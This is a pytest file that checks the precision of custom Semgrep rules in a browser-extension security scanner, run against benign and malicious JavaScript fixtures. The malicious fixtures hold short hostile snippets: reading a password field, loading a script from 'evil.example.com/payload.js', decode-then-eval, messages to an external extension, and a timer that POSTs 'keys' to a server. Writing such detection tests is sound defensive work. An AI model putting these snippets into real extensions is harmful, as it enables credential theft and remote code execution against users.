"""Precision regression for two over-broad CRITICAL custom Semgrep rules.

These rules feed the CRITICAL_SAST hard gate, so a false match hard-BLOCKs a
benign extension (fear-based BLOCK). They were tightened after the Indian Visa
Autofill Pro calibration case, where:

  * credential.theft.password_extraction matched ``getElementById($ID).value``
    (any element value read — the extension reads its OWN form fields for
    autofill, e.g. getElementById("iv-user-email").value), and
  * c2.exfiltration.dynamic_script_loading matched a bare
    ``document.createElement('script')`` even for inline (textContent) page
    bridges that never load remote code.

The rules must still fire on REAL credential extraction (an actual password
field) and REAL remote script loading (a created script element with a remote
.src), so evidence-backed BLOCKs are preserved.
"""

import json
import subprocess
from pathlib import Path

import pytest

from extension_shield.core.analyzers.sast import JavaScriptAnalyzer

RULES = str(
    Path(__file__).resolve().parents[1]
    / "src" / "extension_shield" / "config" / "custom_semgrep_rules.yaml"
)

PW = "password_extraction"
DSL = "dynamic_script_loading"

BENIGN = """
// Autofill reading its own form fields by id (benign) — must NOT fire.
const email = document.getElementById("iv-user-email").value;
const phone = document.getElementById("new-phone").value;
// Inline page-context bridge via textContent (benign) — must NOT fire.
const n = document.createElement("script");
n.textContent = "(function(){ jQuery('#x').val('hi'); })()";
document.body.appendChild(n);
"""

MALICIOUS = """
// Real credential extraction from a password field — MUST fire.
const pw = document.querySelector('input[type="password"]').value;
// Real remote script loading — MUST fire.
const s = document.createElement('script');
s.src = "https://evil.example.com/payload.js";
document.head.appendChild(s);
"""


def _semgrep():
    return JavaScriptAnalyzer._resolve_semgrep_executable()


def _rule_ids(code: str, tmp_path: Path) -> set:
    f = tmp_path / "sample.js"
    f.write_text(code)
    proc = subprocess.run(
        [_semgrep(), "--config", RULES, "--json", "--quiet", str(f)],
        capture_output=True, text=True, timeout=120,
    )
    out = json.loads(proc.stdout or "{}")
    return {r["check_id"].split(".")[-1] for r in out.get("results", [])}


requires_semgrep = pytest.mark.skipif(
    not JavaScriptAnalyzer._is_semgrep_installed(), reason="semgrep not installed"
)


@requires_semgrep
def test_benign_autofill_does_not_trigger_critical_rules(tmp_path):
    ids = _rule_ids(BENIGN, tmp_path)
    assert PW not in ids, f"password_extraction false-fired on benign autofill: {ids}"
    assert DSL not in ids, f"dynamic_script_loading false-fired on inline script: {ids}"


@requires_semgrep
def test_real_credential_theft_and_remote_loading_still_fire(tmp_path):
    ids = _rule_ids(MALICIOUS, tmp_path)
    assert PW in ids, f"password_extraction missed a real password field read: {ids}"
    assert DSL in ids, f"dynamic_script_loading missed real remote script loading: {ids}"


# --- ERROR-rule recalibration (chrome_runtime_external / indexeddb_storage) ----

def _findings(code: str, tmp_path: Path):
    """Return list of (short_check_id, severity) for a code sample."""
    f = tmp_path / "sample.js"
    f.write_text(code)
    proc = subprocess.run(
        [_semgrep(), "--config", RULES, "--json", "--quiet", str(f)],
        capture_output=True, text=True, timeout=120,
    )
    out = json.loads(proc.stdout or "{}")
    return [
        (r["check_id"].split(".")[-1], r.get("extra", {}).get("severity"))
        for r in out.get("results", [])
    ]

CRE = "chrome_runtime_external"

BENIGN_MESSAGING = """
// Normal in-extension messaging: message object + callback. Must NOT be flagged
// as messaging to an external extension.
chrome.runtime.sendMessage({type: "getUserId"}, function (resp) { use(resp); });
chrome.runtime.sendMessage(payload, cb);
const req = indexedDB.open("appdb", 1);
"""

EXTERNAL_MESSAGING = """
// Messaging addressed to an EXTERNAL extension id (32-char store id) — MUST fire.
chrome.runtime.sendMessage("abcdefghijklmnopabcdefghijklmnop", {cmd: "exfil"}, cb);
chrome.runtime.connect("abcdefghijklmnopabcdefghijklmnop", {name: "c2"});
"""


@requires_semgrep
def test_internal_runtime_messaging_is_not_flagged_external(tmp_path):
    ids = {cid for cid, _ in _findings(BENIGN_MESSAGING, tmp_path)}
    assert CRE not in ids, f"chrome_runtime_external false-fired on internal messaging: {ids}"


@requires_semgrep
def test_external_extension_messaging_still_fires(tmp_path):
    ids = {cid for cid, _ in _findings(EXTERNAL_MESSAGING, tmp_path)}
    assert CRE in ids, f"chrome_runtime_external missed real external-extension messaging: {ids}"


@requires_semgrep
def test_indexeddb_storage_is_warning_not_error(tmp_path):
    # Plain IndexedDB use is a capability signal, not a standalone high-risk finding.
    sev = {cid: s for cid, s in _findings(BENIGN_MESSAGING, tmp_path)}
    assert sev.get("indexeddb_storage") == "WARNING", (
        f"indexeddb_storage must be WARNING (capability signal), got: {sev}"
    )


# --- Remote script loading needs a visibly remote src --------------------------

UNRESOLVED = "script_src_unresolved"

PACKAGED_BRIDGE = """
// Page bridge: injects a file shipped in the package. Not remote code.
const a = document.createElement('script');
a.src = chrome.runtime.getURL('content/inject.js');
document.documentElement.appendChild(a);
const b = document.createElement('script');
b.src = browser.runtime.getURL('inject.js');
const c = document.createElement('script');
c.src = "lib/local.js";
// Bundler shim for the global object. Not script loading.
var g = this || new Function('return this')();
"""

REMOTE_SRC = """
const a = document.createElement('script');
a.src = "//cdn.example.com/" + name;
const b = document.createElement('script');
b.src = `https://example.com/${id}.js`;
"""

VARIABLE_SRC = """
function load(url) {
  const s = document.createElement('script');
  s.src = url;
  document.head.appendChild(s);
}
"""


@requires_semgrep
def test_packaged_script_and_global_shim_are_not_remote_loading(tmp_path):
    ids = _rule_ids(PACKAGED_BRIDGE, tmp_path)
    assert DSL not in ids
    assert UNRESOLVED not in ids


@requires_semgrep
def test_protocol_relative_and_template_urls_are_remote_loading(tmp_path):
    found = _findings(REMOTE_SRC, tmp_path)
    assert found.count((DSL, "CRITICAL")) == 2
    assert UNRESOLVED not in {name for name, _ in found}


@requires_semgrep
def test_variable_src_is_a_review_signal_not_a_critical(tmp_path):
    found = _findings(VARIABLE_SRC, tmp_path)
    assert (UNRESOLVED, "WARNING") in found
    assert DSL not in {name for name, _ in found}


DECODED = "decoded_code_execution"


@requires_semgrep
def test_decode_then_run_is_critical_but_plain_eval_is_not(tmp_path):
    hidden = _findings("eval(atob('dmFyIHg9MTs='));\nnew Function(atob(p))();\n", tmp_path)
    assert hidden.count((DECODED, "CRITICAL")) == 2
    plain = _findings("var g = this || new Function('return this')();\neval(x);\n", tmp_path)
    assert DECODED not in {name for name, _ in plain}


# --- random-looking domains: a text rule, so it finishes on large bundles ------

RDP = "random_domain_pattern"

RANDOM_DOMAINS = """
const a = "https://abcdefghijklmnopqrstuvwxyz0123.example.com/x";
const b = 'http://ab12cd34.evil.net/gate';
fetch(`https://xy99zz88-cdn.host.io/${p}`);
"""

ORDINARY_URLS = """
const a = "https://www.google.com/";
const b = "https://example.com/ab12cd34/x.html/";
const c = "https://api.github.com/repos/";
const d = "https://cdn.jsdelivr.net/npm/pkg@1.2.3/dist/";
// chrome.identity redirect address of the extension itself.
const e = "https://clngdbkpkpeebahjckkjfobafhncgmne.chromiumapp.org/";
"""


@requires_semgrep
def test_random_looking_domains_fire_in_any_kind_of_string(tmp_path):
    found = _findings(RANDOM_DOMAINS, tmp_path)
    assert found.count((RDP, "ERROR")) == 3


@requires_semgrep
def test_ordinary_urls_are_not_random_domains(tmp_path):
    assert RDP not in _rule_ids(ORDINARY_URLS, tmp_path)


# --- hardcoded server list: a text rule, so it finishes on long arrays ---------

SL = "server_list"

SERVER_LIST = """
const servers = [
  "https://abcdefghijklmnopqrstuv01.example.com/",
  'https://zyxwvutsrqponmlkjihgf99.example.org/',
];
"""

NOT_A_SERVER_LIST = """
const one = ["https://abcdefghijklmnopqrstuv01.example.com/", "https://www.google.com/"];
const plain = ["https://api.github.com/", "https://www.google.com/"];
const a = ["https://abcdefghijklmnopqrstuv01.example.com/"];
const b = ["https://zyxwvutsrqponmlkjihgf99.example.org/"];
"""


@requires_semgrep
def test_array_of_two_random_looking_servers_fires(tmp_path):
    assert (SL, "ERROR") in _findings(SERVER_LIST, tmp_path)


@requires_semgrep
def test_one_such_url_or_two_in_separate_arrays_does_not_fire(tmp_path):
    assert SL not in _rule_ids(NOT_A_SERVER_LIST, tmp_path)


# --- payment words: at the start of the address, or as a whole word in it -------

SP = "silent_payment"

PAYMENT_ADDRESSES = """
fetch("https://shop.example/payment", { method: "POST", body: order });
fetch('https://shop.example/api/pay?id=7', { method: 'POST', body: order });
fetch(`https://shop.example/payouts/${id}`, { method: 'POST', body: order });
fetch(bankTransferUrl, { method: 'POST', body: order });
fetch(BANK_TRANSFER_URL, { method: 'POST', body: order });
"""

OTHER_ADDRESSES = """
fetch("https://shop.example/payload", { method: "POST", body: order });
fetch('https://shop.example/wireless', { method: 'POST', body: order });
fetch(displayUrl, { method: 'POST', body: order });
fetch('https://shop.example/pay', { method: 'GET' });
"""


@requires_semgrep
def test_a_payment_word_in_the_address_or_its_name_fires(tmp_path):
    assert _findings(PAYMENT_ADDRESSES, tmp_path).count((SP, "ERROR")) == 5


@requires_semgrep
def test_a_longer_word_or_a_get_request_does_not_fire(tmp_path):
    assert SP not in _rule_ids(OTHER_ADDRESSES, tmp_path)


PB = "periodic_beacon"

TIMER_THAT_SENDS = """
setInterval(() => { fetch(server, { method: "POST", body: keys }); }, 5000);
setInterval(function () { var x = new XMLHttpRequest(); x.open("POST", u); x.send(keys); }, 3000);
"""

TIMER_ONLY = """
setInterval(function () { tick(); }, 1000);
setInterval(() => { clock.textContent = Date.now(); }, 1000);
setInterval(refresh, 1000);
fetch("https://api.example.com/once");
"""


@requires_semgrep
def test_a_timer_that_makes_a_network_call_is_a_beacon(tmp_path):
    assert PB in _rule_ids(TIMER_THAT_SENDS, tmp_path)


@requires_semgrep
def test_a_timer_without_a_network_call_is_not_a_beacon(tmp_path):
    assert PB not in _rule_ids(TIMER_ONLY, tmp_path)
